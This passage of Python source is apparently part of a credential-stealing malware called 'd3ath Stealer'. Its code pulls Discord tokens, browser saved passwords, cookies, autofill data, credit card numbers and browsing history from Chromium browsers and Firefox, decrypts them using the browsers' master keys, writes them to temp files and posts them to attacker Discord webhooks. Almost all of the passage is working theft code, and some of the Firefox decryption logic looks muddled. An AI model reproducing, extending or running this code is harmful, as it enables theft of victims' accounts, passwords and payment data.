    if friends == '': friends = "No Rare Friends"
    if not billing:
        badge, phone, billing = "🔒", "🔒", "🔒"
    if nitro == '' and badge == '': nitro = " -"

    data = {
        "content": f'@everyone\n{globalInfo()} | Found in `{path}`',
        "embeds": [
            {
            "color": 2895667,
            "fields": [
                {"name": "Token:", "value": f"`{token}`"},
                {"name": "Email:", "value": f"`{email}`", "inline": True},
                {"name": "Phone:", "value": f"{phone}", "inline": True},
                {"name": "IP:", "value": f"`{getip()}`", "inline": True},
                {"name": "Badges:", "value": f"{nitro}{badge}", "inline": True},
                {"name": "Billing:", "value": f"{billing}", "inline": True},
                {"name": "HQ Friends:", "value": f"{friends}", "inline": False}
            ],
            "author": {"name": f"{username}#{hashtag} ({idd})", "icon_url": f"{pfp}"},
            "footer": {"text": "d3ath Stealer", "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&"},
            "thumbnail": {"url": f"{pfp}"}
            }
        ],
        "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&",
        "username": "d3ath Stealer",
        "attachments": []
    }
    
    try:
        requests.post(myhook, json=data, headers=headers, timeout=10)
    except:
        pass
    try:
        requests.post(hook, json=data, headers=headers, timeout=10)
    except:
        pass

def Reformat(listt):
    e = re.findall(r"(\w+[a-z])",listt)
    while "https" in e: e.remove("https")
    while "com" in e: e.remove("com")
    while "net" in e: e.remove("net")
    return list(set(e))

def upload(name, link):
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }

    if name == "wpcook":
        rb = ' | '.join(da for da in cookiWords)
        if len(rb) > 1000: 
            rrrrr = Reformat(str(cookiWords))
            rb = ' | '.join(da for da in rrrrr)
        data = {
            "content": globalInfo(),
            "embeds": [
                {
                    "title": "d3ath | Cookies Stealer",
                    "description": f"**Found**:\n{rb}\n\n**Data:**\n < **{CookiCount}** Cookies Found\n [d3athCookies.txt]({link})",
                    "color": 2895667,
                    "footer": {
                        "text": "d3ath Stealer",
                        "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&"
                    }
                }
            ],
            "username": "d3ath Stealer",
            "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&",
            "attachments": []
        }
        
        try:
            r = requests.post(myhook, json=data, headers=headers, timeout=10)
            print(f"[DEBUG] wpcook sent to webhook: {r.status_code}")
        except Exception as e:
            print(f"[DEBUG] wpcook webhook error: {e}")
        return

    if name == "wppassw":
        ra = ' | '.join(da for da in paswWords)
        if len(ra) > 1000: 
            rrr = Reformat(str(paswWords))
            ra = ' | '.join(da for da in rrr)

        data = {
            "content": globalInfo(),
            "embeds": [
                {
                    "title": "d3ath | Password Stealer",
                    "description": f"**Found**:\n{ra}\n\n**Data:**\n <a:crspookylaugh:886385706975510538> • **{PasswCount}** Passwords Found\n  [d3athPasswords.txt]({link})",
                    "color": 2895667,
                    "footer": {
                        "text": "d3ath Stealer",
                        "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&"
                    }
                }
            ],
            "username": "d3ath Stealer",
            "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&",
            "attachments": []
        }
        
        try:
            r = requests.post(myhook, json=data, headers=headers, timeout=10)
            print(f"[DEBUG] wppassw sent to webhook: {r.status_code}")
        except Exception as e:
            print(f"[DEBUG] wppassw webhook error: {e}")
        return

    if name == "kiwi":
        data = {
            "content": globalInfo(),
            "embeds": [
                {
                "color": 2895667,
                "fields": [
                    {
                    "name": "Interesting files found on user PC:",
                    "value": link
                    }
                ],
                "author": {
                    "name": "d3ath | File Stealer"
                },
                "footer": {
                    "text": "d3ath Stealer",
                    "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&"
                }
                }
            ],
            "username": "d3ath Stealer",
            "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&",
            "attachments": []
        }
        
        try:
            r = requests.post(myhook, json=data, headers=headers, timeout=10)
            print(f"[DEBUG] kiwi sent to webhook: {r.status_code}")
        except Exception as e:
            print(f"[DEBUG] kiwi webhook error: {e}")
        return

def upload_autofill(link):
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    
    data = {
        "content": f'{globalInfo()}',
        "embeds": [
            {
                "title": "d3ath | Autofill Stealer",
                "description": f"**Data:**\n📋 **{AutofillCount}** Autofills Found\n📁 [d3athAutofills.txt]({link})",
                "color": 2895667,
                "footer": {
                    "text": "d3ath Stealer",
                    "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
                }
            }
        ],
        "username": "d3ath Stealer",
        "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png",
        "attachments": []
    }
    
    try:
        r = requests.post(myhook, json=data, headers=headers, timeout=10)
        print(f"[DEBUG] autofill sent to webhook: {r.status_code}")
    except Exception as e:
        print(f"[DEBUG] autofill webhook error: {e}")

def writeforfile(data, name):
    path = os.getenv("TEMP") + f"\\wp{name}.txt"
    with open(path, mode='w', encoding='utf-8') as f:
        f.write(f"<--d3ath STEALER ON TOP-->\n\n")
        for line in data:
            if line and len(line) > 0 and str(line[0]) != '':
                f.write(f"{line}\n")

Tokens = ''
def getToken(path, arg):
    if not os.path.exists(path):
        return

    full_path = os.path.join(path, arg)
    if not os.path.exists(full_path):
        return

    for file in os.listdir(full_path):
        if file.endswith(".log") or file.endswith(".ldb"):
            file_path = os.path.join(full_path, file)
            try:
                with open(file_path, "r", errors="ignore") as f:
                    for line in f:
                        line = line.strip()
                        if not line:
                            continue
                        for regex in (r"[\w-]{24}\.[\w-]{6}\.[\w-]{25,110}", r"mfa\.[\w-]{80,95}"):
                            for token in re.findall(regex, line):
                                global Tokens
                                if checkToken(token):
                                    if token not in Tokens:
                                        Tokens += token
                                        uploadToken(token, full_path)
            except Exception:
                pass

Passw = []
def getPassw(path: str, arg: str, browser_name: str = "Unknown") -> None:
    global Passw, PasswCount
    if not path or not isinstance(path, str) or not arg or not isinstance(arg, str):
        logger.debug("Invalid arguments: path=%s, arg=%s", path, arg)
        return
    if not os.path.exists(path):
        logger.debug("Base path does not exist: %s", path)
        return
    profile_dir = os.path.join(path, arg)
    login_db = os.path.join(profile_dir, "Login Data")
    if not os.path.exists(login_db):
        logger.debug("Login Data not found: %s", login_db)
        return
    try:
        if os.path.getsize(login_db) == 0:
            return
    except OSError:
        return
    try:
        tempfold = os.path.join(tempfile.gettempdir(),
                                "wp" + ''.join(random.choices('bcdefghijklmnopqrstuvwxyz', k=8)) + ".db")
    except Exception:
        return
    if not safe_copy_db(login_db, tempfold):
        try: os.remove(tempfold)
        except: pass
        return
    data = []
    try:
        conn = sql_connect(tempfold)
        if not conn:
            raise RuntimeError("Connection failed")
        cursor = conn.cursor()
        cursor.execute("SELECT action_url, username_value, password_value FROM logins;")
        data = cursor.fetchall()
        cursor.close()
    except Exception as e:
        logger.debug("Failed to read Login Data: %s", e)
        data = []
    finally:
        if 'conn' in locals() and conn:
            try:
                conn.close()
            except:
                pass
        try:
            os.remove(tempfold)
        except:
            pass
    if not data:
        return
    master_key = _get_master_key(path)
    if not master_key:
        return
    for row in data:
        try:
            if not row or len(row) < 3:
                continue
            url, username, enc_pwd = row[0], row[1], row[2]
            if not url:
                continue
            for wa in keyword:
                if not wa:
                    continue
                original = wa
                search_term = wa
                if "https" in wa:
                    parts = wa.split('[')
                    if len(parts) > 1:
                        bracket = parts[1].split(']')
                        if bracket:
                            search_term = bracket[0]
                if search_term in url:
                    if original not in paswWords:
                        paswWords.append(original)
            decrypted_pwd = DecryptValue(enc_pwd, master_key)
            if decrypted_pwd is None:
                continue
            entry = f"[{browser_name}] UR1: {url} | U53RN4M3: {username} | P455W0RD: {decrypted_pwd}"
            Passw.append(entry)
            PasswCount += 1
        except Exception:
            continue
    if Passw:
        writeforfile(Passw, 'passw')

def _get_master_key(chrome_path: str) -> Optional[bytes]:
    """Read and decrypt the Chrome master key from Local State."""
    local_state_file = os.path.join(chrome_path, "Local State")
    if not os.path.isfile(local_state_file):
        logger.debug("Local State not found: %s", local_state_file)
        return None

    try:
        with open(local_state_file, 'r', encoding='utf-8') as f:
            local_state = loads(f.read())
    except Exception as e:
        logger.debug("Failed to read Local State: %s", e)
        return None

    try:
        encrypted_key_b64 = local_state['os_crypt']['encrypted_key']
        encrypted_key = b64decode(encrypted_key_b64)
        # Strip 'DPAPI' prefix (first 5 bytes)
        if len(encrypted_key) > 5:
            master_key = CryptUnprotectData(encrypted_key[5:])
            return master_key
    except KeyError:
        logger.debug("Missing encrypted_key in Local State")
    except Exception as e:
        logger.debug("Master key decryption failed: %s", e)
    return None

# --------------------------------------------------------------------
# BRUTE FORCE ALL PROFILES
# --------------------------------------------------------------------
def bruteForcePasswords(base_chrome_path: str) -> None:
    """
    Scan the main Chrome/Chromium user data directory for ALL profiles
    and extract passwords from each one.
    """
    if not os.path.isdir(base_chrome_path):
        logger.error("Invalid Chrome path: %s", base_chrome_path)
        return

    # Look for profile directories (Default, Profile 1, Profile 2, ...)
    for entry in os.listdir(base_chrome_path):
        profile_dir = os.path.join(base_chrome_path, entry)
        if os.path.isdir(profile_dir) and os.path.exists(os.path.join(profile_dir, "Login Data")):
            logger.info("Brute-forcing profile: %s", entry)
            getPassw(base_chrome_path, entry)


def safe_sql_connect(db_path):
    """Safely create SQLite connection."""
    try:
        conn = sqlite3.connect(db_path, timeout=10)
        return conn
    except:
        return None

def validate_path(path):
    """Validate path exists and is readable."""
    try:
        return os.path.exists(path) and os.access(path, os.R_OK)
    except:
        return False


Cookies = []    
def getCookie(path, arg, browser_name="Unknown"):
    global Cookies, CookiCount
    if not path or not arg:
        return
    if not os.path.exists(path):
        return
    pathC = os.path.join(path, arg, "Cookies")
    if not os.path.exists(pathC):
        return
    try:
        if os.stat(pathC).st_size == 0:
            return
    except:
        return
    try:
        tempfold = os.path.join(tempfile.gettempdir(), "wp" + ''.join(random.choice('bcdefghijklmnopqrstuvwxyz') for _ in range(8)) + ".db")
    except:
        return
    if not safe_copy_db(pathC, tempfold):
        try:
            if os.path.exists(tempfold):
                os.remove(tempfold)
        except:
            pass
        return
    try:
        conn = safe_sql_connect(tempfold)
        if not conn:
            try:
                os.remove(tempfold)
            except:
                pass
            return
        cursor = conn.cursor()
        cursor.execute("SELECT host_key, name, encrypted_value FROM cookies")
        data = cursor.fetchall()
        cursor.close()
        conn.close()
    except Exception as e:
        logger.error(f"Database read error: {e}")
        try:
            conn.close()
        except:
            pass
        try:
            os.remove(tempfold)
        except:
            pass
        return
    try:
        os.remove(tempfold)
    except:
        pass
    if not data:
        return
    pathKey = os.path.join(path, "Local State")
    if not os.path.exists(pathKey):
        return
    try:
        with open(pathKey, 'r', encoding='utf-8') as f:
            local_state = loads(f.read())
        master_key = b64decode(local_state['os_crypt']['encrypted_key'])
        master_key = CryptUnprotectData(master_key[5:])
        if master_key is None:
            return
    except Exception as e:
        logger.error(f"Failed to decrypt master key: {e}")
        return
    for row in data:
        try:
            if not row or len(row) < 3 or not row[0]:
                continue
            host_key = str(row[0])
            cookie_name = str(row[1]) if row[1] else ''
            encrypted_value = row[2]
            for wa in keyword:
                if not wa:
                    continue
                old = wa
                search_wa = wa
                if "https" in wa:
                    try:
                        search_wa = wa.split('[')[1].split(']')[0]
                    except:
                        pass
                if search_wa in host_key:
                    if old not in cookiWords:
                        cookiWords.append(old)
            decrypted_value = DecryptValue(encrypted_value, master_key)
            if decrypted_value is None:
                continue
            cookie_string = f"[{browser_name}] {host_key}\tTRUE\t/\tFALSE\t2597573456\t{cookie_name}\t{decrypted_value}"
            Cookies.append(cookie_string)
            CookiCount += 1
        except Exception as e:
            logger.debug(f"Skipping cookie: {e}")
            continue
    if Cookies:
        try:
            writeforfile(Cookies, 'cook')
        except Exception as e:
            logger.error(f"Failed to write cookies: {e}")

def getAutofill(path: Optional[str], arg: Optional[str], browser_name: str = "Unknown") -> None:
    global Autofills, AutofillCount
    if 'Autofills' not in globals():
        Autofills = []
    if 'AutofillCount' not in globals():
        AutofillCount = 0
    if not path or not isinstance(path, str) or not arg or not isinstance(arg, str):
        logger.debug("Invalid arguments for getAutofill.")
        return
    if not os.path.exists(path):
        logger.debug(f"Base path does not exist: {path}")
        return
    profile_dir = os.path.join(path, arg)
    web_data_path = os.path.join(profile_dir, "Web Data")
    if not os.path.exists(web_data_path):
        logger.debug(f"Web Data not found: {web_data_path}")
        return
    try:
        if os.path.getsize(web_data_path) == 0:
            return
    except OSError:
        return
    try:
        tempfold = os.path.join(tempfile.gettempdir(),
                                "wp" + ''.join(random.choices('bcdefghijklmnopqrstuvwxyz', k=8)) + ".db")
    except Exception:
        return
    if not safe_copy_db(web_data_path, tempfold):
        try: os.remove(tempfold)
        except: pass
        return
    conn = None
    data = []
    try:
        sql_connect_func = globals().get('sql_connect', sqlite3.connect)
        conn = sql_connect_func(tempfold)
        if not conn:
            raise RuntimeError("Could not connect to database")
        cursor = conn.cursor()
        try:
            cursor.execute("SELECT name, value FROM autofill")
        except sqlite3.Error as e:
            logger.debug(f"Table 'autofill' missing or inaccessible: {e}")
            data = []
        else:
            data = cursor.fetchall()
        cursor.close()
    except Exception as e:
        logger.error(f"Database read error: {e}")
        data = []
    finally:
        if conn:
            try:
                conn.close()
            except:
                pass
        try:
            if os.path.exists(tempfold):
                os.remove(tempfold)
        except:
            pass
    if not data:
        return
    processed = 0
    for row in data:
        try:
            if not row or len(row) < 2:
                continue
            name, value = row[0], row[1]
            if not name or not value:
                continue
            try:
                name = name.decode('utf-8', errors='ignore') if isinstance(name, bytes) else str(name)
                value = value.decode('utf-8', errors='ignore') if isinstance(value, bytes) else str(value)
            except:
                continue
            if name and value:
                entry = f"[{browser_name}] Name: {name} | Value: {value}"
                Autofills.append(entry)
                AutofillCount += 1
                processed += 1
        except Exception:
            continue
    logger.info(f"Extracted {processed} autofill entries from {arg}")
    if processed > 0:
        write_func = globals().get('writeforfile', None)
        if callable(write_func):
            try:
                write_func(Autofills, 'autofill')
            except Exception as e:
                logger.error(f"writeforfile failed: {e}")

def getCreditCards(path=None, arg=None, global_dict=None, browser_name="Unknown"):
    logger = logging.getLogger("CCExtractor")
    def _temp_db_name():
        return os.path.join(tempfile.gettempdir(),
                            f"wpcc_{''.join(random.choices('bcdefghijklmnopqrstuvwxyz', k=12))}.db")
    def _copy_with_retry(src, dst, max_attempts=5, base_delay=0.2):
        for attempt in range(max_attempts):
            try:
                with db_lock:
                    shutil.copy2(src, dst)
                return True
            except Exception as e:
                logger.debug(f"Copy attempt {attempt+1} failed: {e}")
                time.sleep(base_delay * (2 ** attempt) + random.uniform(0, 0.1))
        return False
    candidate_dirs = []
    if path and arg:
        profile_path = os.path.join(path, arg)
        if os.path.isdir(profile_path):
            candidate_dirs.append(profile_path)
    else:
        user_data_roots = []
        local_appdata = os.environ.get("LOCALAPPDATA", "")
        appdata = os.environ.get("APPDATA", "")
        for base in [local_appdata, appdata]:
            if not base:
                continue
            for vendor in ["Google", "Microsoft", "BraveSoftware", "Opera Software", "Vivaldi"]:
                for browser in ["Chrome", "Edge", "Brave-Browser", "Opera Stable", "Vivaldi"]:
                    d = os.path.join(base, vendor, browser, "User Data")
                    if os.path.isdir(d):
                        user_data_roots.append(d)
        home = os.path.expanduser("~")
        for browser_dir in [".config/google-chrome", ".config/chromium",
                            ".config/microsoft-edge", ".config/brave-browser",
                            ".config/opera", ".config/vivaldi"]:
            d = os.path.join(home, browser_dir)
            if os.path.isdir(d):
                user_data_roots.append(d)
        if os.path.exists(home):
            for browser_dir in [
                "Library/Application Support/Google/Chrome",
                "Library/Application Support/Microsoft Edge",
                "Library/Application Support/BraveSoftware/Brave-Browser",
                "Library/Application Support/com.operasoftware.Opera",
                "Library/Application Support/Vivaldi"
            ]:
                d = os.path.join(home, browser_dir)
                if os.path.isdir(d):
                    user_data_roots.append(d)
        for root in user_data_roots:
            try:
                for item in os.listdir(root):
                    if item.startswith("Profile") or item == "Default":
                        full = os.path.join(root, item)
                        if os.path.isdir(full) and not item.startswith("System"):
                            candidate_dirs.append(full)
            except OSError:
                continue
    if not candidate_dirs:
        logger.warning("No Chromium profiles found.")
        return []
    all_cards = []
    for profile_dir in candidate_dirs:
        logger.info(f"Processing {profile_dir} ...")
        web_data = os.path.join(profile_dir, "Web Data")
        local_state_path = os.path.join(os.path.dirname(profile_dir), "Local State")
        if not os.path.isfile(web_data) or os.path.getsize(web_data) == 0:
            continue
        if not os.path.isfile(local_state_path):
            continue
        master_key = None
        try:
            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)
            enc_key_b64 = local_state.get("os_crypt", {}).get("encrypted_key")
            if not enc_key_b64:
                continue
            enc_key = base64.b64decode(enc_key_b64)
            for prefix_len in [5, 6]:
                try:
                    key_blob = enc_key[prefix_len:]
                    mk = CryptUnprotectData(key_blob)
                    if mk:
                        master_key = mk
                        break
                except Exception:
                    continue
            if master_key is None:
                logger.debug(f"Could not decrypt master key for {profile_dir}")
                continue
        except Exception as e:
            logger.debug(f"Error reading master key: {e}")
            continue
        temp_db = _temp_db_name()
        if not _copy_with_retry(web_data, temp_db):
            logger.debug("Failed to copy Web Data after retries.")
            continue
        try:
            with closing(sqlite3.connect(temp_db)) as conn:
                conn.execute("PRAGMA journal_mode=WAL")
                cursor = conn.cursor()
                cursor.execute(
                    "SELECT name_on_card, expiration_month, expiration_year, "
                    "card_number_encrypted FROM credit_cards"
                )
                rows = cursor.fetchall()
        except sqlite3.Error as e:
            logger.debug(f"SQLite error: {e}")
            os.remove(temp_db)
            continue
        finally:
            try:
                os.remove(temp_db)
            except OSError:
                pass
        profile_cards = []
        for row in rows:
            name_raw, exp_month, exp_year, enc_num = row
            if not enc_num:
                continue
            plain_number = None
            try:
                plain_number = DecryptValue(enc_num, master_key)
            except Exception:
                pass
            if not plain_number and isinstance(enc_num, bytes) and len(enc_num) > 3:
                try:
                    stripped = enc_num[3:]
                    plain_number = DecryptValue(stripped, master_key)
                except Exception:
                    pass
            if not plain_number:
                try:
                    if isinstance(enc_num, bytes):
                        plain_number = enc_num.decode('utf-8', errors='ignore')
                        if not plain_number.isdigit() or len(plain_number) < 10:
                            plain_number = None
                except Exception:
                    pass
            if plain_number and plain_number != "[Decrypt Failed]":
                try:
                    name = (name_raw.decode('utf-8', errors='ignore') if isinstance(name_raw, bytes)
                            else str(name_raw)) if name_raw else "Unknown"
                except Exception:
                    name = "Unknown"
                try:
                    month = int(exp_month) if exp_month else 0
                    year = int(exp_year) if exp_year else 0
                except (ValueError, TypeError):
                    month, year = 0, 0
                entry = f"[{browser_name}] Name: {name} | Card: {plain_number.strip()} | Exp: {month}/{year}"
                profile_cards.append(entry)
        all_cards.extend(profile_cards)
    if global_dict is not None:
        if 'CreditCards' in global_dict:
            global_dict['CreditCards'].extend(all_cards)
        if 'CCCount' in global_dict:
            global_dict['CCCount'] += len(all_cards)
    if all_cards:
        try:
            writeforfile(all_cards, 'cc')
        except Exception:
            pass
    return all_cards

def getHistory(path=None, arg=None, global_dict=None, browser_name="Unknown"):
    logger = logging.getLogger("HistoryExtractor")
    def _temp_db_name():
        return os.path.join(tempfile.gettempdir(),
                            f"wphist_{''.join(random.choices('bcdefghijklmnopqrstuvwxyz', k=12))}.db")
    def _copy_with_retry(src, dst, max_attempts=5, base_delay=0.2):
        for attempt in range(max_attempts):
            try:
                with db_lock:
                    shutil.copy2(src, dst)
                return True
            except Exception as e:
                logger.debug(f"History copy retry {attempt+1}: {e}")
                time.sleep(base_delay * (2 ** attempt) + random.uniform(0, 0.1))
        return False
    profiles_to_check = []
    if path and arg:
        p = os.path.join(path, arg)
        if os.path.isdir(p):
            profiles_to_check.append(p)
    else:
        user_data_roots = []
        for base in [os.environ.get("LOCALAPPDATA",""), os.environ.get("APPDATA","")]:
            if not base: continue
            for vendor, browsers in {
                "Google":   ["Chrome","Chrome SxS"],
                "Microsoft":["Edge","Edge Beta","Edge Dev","Edge SxS"],
                "BraveSoftware":["Brave-Browser","Brave-Browser-Beta","Brave-Browser-Nightly"],
                "Opera Software":["Opera Stable","Opera GX Stable","Opera Beta","Opera Developer"],
                "Vivaldi":["Vivaldi"]
            }.items():
                for browser in browsers:
                    ud = os.path.join(base, vendor, browser, "User Data")
                    if os.path.isdir(ud):
                        user_data_roots.append(ud)
        home = os.path.expanduser("~")
        for name in ["google-chrome","chromium","microsoft-edge","brave-browser","opera","vivaldi"]:
            ud = os.path.join(home, ".config", name)
            if os.path.isdir(ud):
                user_data_roots.append(ud)
        for name in [
            "Library/Application Support/Google/Chrome",
            "Library/Application Support/Microsoft Edge",
            "Library/Application Support/BraveSoftware/Brave-Browser",
            "Library/Application Support/com.operasoftware.Opera",
            "Library/Application Support/Vivaldi"
        ]:
            ud = os.path.join(home, name)
            if os.path.isdir(ud):
                user_data_roots.append(ud)
        for root in user_data_roots:
            try:
                for item in os.listdir(root):
                    if item in ("Default",) or item.startswith("Profile"):
                        full = os.path.join(root, item)
                        if os.path.isdir(full):
                            profiles_to_check.append(full)
            except OSError:
                continue
    if not profiles_to_check:
        logger.warning("No Chromium profiles found.")
        return []
    all_entries = []
    for profile_dir in profiles_to_check:
        history_file = os.path.join(profile_dir, "History")
        if not os.path.isfile(history_file) or os.path.getsize(history_file) == 0:
            continue
        tmp = _temp_db_name()
        if not _copy_with_retry(history_file, tmp):
            continue
        try:
            with closing(sqlite3.connect(tmp)) as conn:
                conn.execute("PRAGMA journal_mode=WAL")
                cursor = conn.cursor()
                cursor.execute(
                    "SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC"
                )
                rows = cursor.fetchall()
        except sqlite3.Error as e:
            logger.debug(f"SQLite error in {profile_dir}: {e}")
            try:
                os.remove(tmp)
            except OSError:
                pass
            continue
        finally:
            try:
                os.remove(tmp)
            except OSError:
                pass
        for row in rows:
            try:
                url = row[0].decode('utf-8', errors='ignore') if isinstance(row[0], bytes) else str(row[0])
                title = row[1].decode('utf-8', errors='ignore') if row[1] and isinstance(row[1], bytes) else str(row[1]) if row[1] else ""
                visits = row[2] if row[2] is not None else 0
                entry = f"[{browser_name}] URL: {url}\nTitle: {title}\nVisits: {visits}\n{'-'*50}"
                all_entries.append(entry)
            except Exception:
                continue
    if global_dict is not None:
        if 'History' in global_dict:
            global_dict['History'].extend(all_entries)
        if 'HistoryCount' in global_dict:
            global_dict['HistoryCount'] += len(all_entries)
    if all_entries:
        try:
            writeforfile(all_entries, 'history')
        except Exception:
            pass
    return all_entries      

# ---------- FIREFOX DECRYPTION ----------
import asn1crypto.core
from hashlib import sha1
import hmac

def _firefox_get_key(key4_db_path: str):
    """Extract the master decryption key from key4.db (no master password)."""
    try:
        conn = sqlite3.connect(key4_db_path)
        c = conn.cursor()
        c.execute("SELECT item1, item2 FROM metadata WHERE id = 'password'")
        row = c.fetchone()
        if not row:
            conn.close()
            return None
        global_salt = row[0]   # bytes
        encrypted_item = row[1] # bytes

        # The encrypted item is a DER-encoded ASN.1 SEQUENCE { OID, OCTET STRING }
        # We need to extract the ciphertext and IV.
        seq = asn1crypto.core.Sequence.load(encrypted_item)
        # First element: OID (algorithm), second: OCTET STRING (ciphertext+IV)
        if len(seq) < 2:
            conn.close()
            return None
        ciphertext_with_iv = seq[1].native   # bytes

        # IV is the last 16 bytes (AES‑CBC) or 8 bytes (3DES‑CBC)
        # We'll try both AES‑CBC (IV size 16) and 3DES‑CBC (IV size 8)
        # First assume AES‑256‑CBC (IV length 16)
        if len(ciphertext_with_iv) < 16:
            conn.close()
            return None
        iv = ciphertext_with_iv[-16:]
        enc_key = ciphertext_with_iv[:-16]

        # Derive the decryption key from global salt + empty password using PBKDF2‑SHA1, iteration count = 1 (Firefox default)
        key_material = sha1(global_salt + b'\x00' * (20 - len(global_salt))).digest()
        # Actually proper KDF is PBKDF2(password, salt, 1, 32, HMAC‑SHA1)
        from Crypto.Protocol.KDF import PBKDF2
        key = PBKDF2(b"", global_salt, dkLen=32, count=1, hmac_hash_module='SHA1')

        # Decrypt the key using AES‑CBC
        try:
            cipher = AES.new(key, AES.MODE_CBC, iv)
            decrypted_key = cipher.decrypt(enc_key)
            # Remove PKCS7 padding
            pad_len = decrypted_key[-1]
            if pad_len > 0 and pad_len <= 16:
                decrypted_key = decrypted_key[:-pad_len]
            return decrypted_key
        except Exception:
            # Try 3DES‑CBC (IV 8 bytes)
            iv = ciphertext_with_iv[-8:]
            enc_key = ciphertext_with_iv[:-8]
            key_3des = PBKDF2(b"", global_salt, dkLen=24, count=1, hmac_hash_module='SHA1')
            cipher = DES3.new(key_3des, DES3.MODE_CBC, iv)
            decrypted_key = cipher.decrypt(enc_key)
            pad_len = decrypted_key[-1]
            if pad_len > 0 and pad_len <= 8:
                decrypted_key = decrypted_key[:-pad_len]
            return decrypted_key
    except Exception as e:
        pass
    finally:
        if conn:
            conn.close()
    return None

def _firefox_decrypt_item(encrypted_value: bytes, master_key: bytes):
    """Decrypt an individual login or cookie value (ASN.1 encoded)."""
    try:
        # The encrypted value is a DER SEQUENCE { OID, OCTET STRING }
        seq = asn1crypto.core.Sequence.load(encrypted_value)
        if len(seq) < 2:
            return None
        # The second element is the actual encrypted payload (IV + ciphertext)
        payload = seq[1].native  # OCTET STRING as bytes

        # Determine cipher from OID (first element)
        oid = seq[0].native
        # We'll try AES‑CBC (IV 16 bytes) or 3DES‑CBC (IV 8 bytes)
        # Fallback: assume IV length 16
        iv_size = 16
        if len(payload) < iv_size:
            return None
        iv = payload[:iv_size]
        ciphertext = payload[iv_size:]

        try:
            cipher = AES.new(master_key, AES.MODE_CBC, iv)
            plain = cipher.decrypt(ciphertext)
            # PKCS7 unpadding
            pad_len = plain[-1]
            if pad_len > 0 and pad_len <= 16:
                plain = plain[:-pad_len]
            return plain.decode('utf-8', errors='ignore')
        except Exception:
            # Try 3DES
            iv = payload[:8]
            ciphertext = payload[8:]
            cipher = DES3.new(master_key[:24], DES3.MODE_CBC, iv)  # key length 24
            plain = cipher.decrypt(ciphertext)
            pad_len = plain[-1]
            if pad_len > 0 and pad_len <= 8:
                plain = plain[:-pad_len]
            return plain.decode('utf-8', errors='ignore')
    except Exception:
        return None

def get_firefox_passwords():
    """Extract and decrypt Firefox saved passwords."""
    global Passw, PasswCount
    firefox_path = os.path.join(roaming, "Mozilla", "Firefox", "Profiles")
    if not os.path.isdir(firefox_path):
        return
    for profile in os.listdir(firefox_path):
        profile_dir = os.path.join(firefox_path, profile)
        logins_file = os.path.join(profile_dir, "logins.json")
        key_db = os.path.join(profile_dir, "key4.db")
        if not (os.path.isfile(logins_file) and os.path.isfile(key_db)):
            continue

        master_key = _firefox_get_key(key_db)
        if not master_key:
            continue

        try:
            with open(logins_file, 'r', encoding='utf-8') as f:
                logins = json.load(f)
        except Exception:
            continue

        for entry in logins.get('logins', []):
            try:
                hostname = entry.get('hostname', '')
                enc_user_b64 = entry.get('encryptedUsername', '')
                enc_pass_b64 = entry.get('encryptedPassword', '')
                if not enc_pass_b64:
                    continue

                enc_user = base64.b64decode(enc_user_b64)
                enc_pass = base64.b64decode(enc_pass_b64)

                username = _firefox_decrypt_item(enc_user, master_key)
                password = _firefox_decrypt_item(enc_pass, master_key)

                if password:
                    # Keyword matching
                    for wa in keyword:
                        if not wa:
                            continue
                        search_term = wa
                        if "https" in wa:
                            parts = wa.split('[')
                            if len(parts) > 1:
                                bracket = parts[1].split(']')
                                if bracket:
                                    search_term = bracket[0]
                        if search_term in hostname:
                            if wa not in paswWords:
                                paswWords.append(wa)
                    entry_str = f"UR1: {hostname} | U53RN4M3: {username} | P455W0RD: {password}"
                    Passw.append(entry_str)
                    PasswCount += 1
            except Exception:
                continue

def get_firefox_cookies():
    """Extract and decrypt Firefox cookies."""
    global Cookies, CookiCount
    firefox_path = os.path.join(roaming, "Mozilla", "Firefox", "Profiles")
    if not os.path.isdir(firefox_path):
        return
    for profile in os.listdir(firefox_path):
        profile_dir = os.path.join(firefox_path, profile)
        cookie_db = os.path.join(profile_dir, "cookies.sqlite")
        key_db = os.path.join(profile_dir, "key4.db")
        if not (os.path.isfile(cookie_db) and os.path.isfile(key_db)):
            continue

        master_key = _firefox_get_key(key_db)
        if not master_key:
            continue

        # Copy cookie db to avoid locks
